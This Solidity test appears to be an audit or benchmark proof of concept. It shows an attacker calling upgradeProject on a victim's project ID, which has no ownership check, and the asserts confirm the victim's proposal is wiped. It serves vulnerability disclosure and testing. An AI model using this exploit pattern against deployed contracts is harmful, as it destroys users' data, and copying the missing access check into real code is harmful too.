// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA77);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Victim creates a project + proposal request through a real entry point.
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "dmljdGlt", "https://victim.example");

        (, bytes32 reqPropBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(reqPropBefore != bytes32(0), "victim proposal not set");

        // Attacker calls upgradeProject on the victim's projectId: no ownership check.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("attackerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not wipe victim project");

        (, bytes32 reqPropAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(reqPropAfter, bytes32(0), "victim proposal not wiped");
    }
}

